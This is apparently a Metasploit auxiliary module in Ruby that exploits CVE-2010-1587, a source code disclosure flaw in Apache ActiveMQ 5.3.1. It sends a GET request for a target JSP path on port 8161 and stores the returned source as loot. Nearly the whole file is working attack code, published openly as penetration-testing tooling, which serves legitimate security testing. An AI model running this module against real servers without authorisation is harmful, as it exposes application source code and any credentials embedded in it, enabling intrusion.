##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report
  include Msf::Auxiliary::Scanner

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Apache ActiveMQ JSP Files Source Disclosure',
        'Description' => %q{
          This module exploits a source code disclosure in Apache ActiveMQ. The
          vulnerability is due to the Jetty's ResourceHandler handling of specially crafted
          URI's starting with //. It has been tested successfully on Apache ActiveMQ 5.3.1
          over Windows 2003 SP2 and Ubuntu 10.04.
        },
        'License' => MSF_LICENSE,
        'DisclosureDate' => '2010-04-22',
        'Author' => [
          'Veerendra G.G', # Vulnerability discovery
          'juan vazquez' # Metasploit module
        ],
        'References' => [
          [ 'CVE', '2010-1587' ],
          [ 'OSVDB', '64020' ],
          [ 'BID', '39636' ],
          [ 'URL', 'https://issues.apache.org/jira/browse/AMQ-2700' ]
        ],
        'Notes' => {
          'Reliability' => UNKNOWN_RELIABILITY,
          'Stability' => UNKNOWN_STABILITY,
          'SideEffects' => UNKNOWN_SIDE_EFFECTS
        }
      )
    )

    register_options(
      [
        Opt::RPORT(8161),
        OptString.new('TARGETURI', [true, 'Path to the JSP file to disclose source code', '/admin/index.jsp'])
      ]
    )
  end

  def run_host(ip)
    print_status("#{Rex::Socket.to_authority(rhost, rport)} - Sending request...")
    uri = normalize_uri(target_uri.path)
    res = send_request_cgi({
      'uri' => uri,
      'method' => 'GET',
    })

    if res and res.code == 200
      contents = res.body
      fname = File.basename(datastore['TARGETURI'])
      path = store_loot(
        'apache.activemq',
        'text/plain',
        ip,
        contents,
        fname
      )
      print_status("#{Rex::Socket.to_authority(rhost, rport)} - File saved in: #{path}")
    else
      print_error("#{Rex::Socket.to_authority(rhost, rport)} - Failed to retrieve file")
      return
    end
  end
end
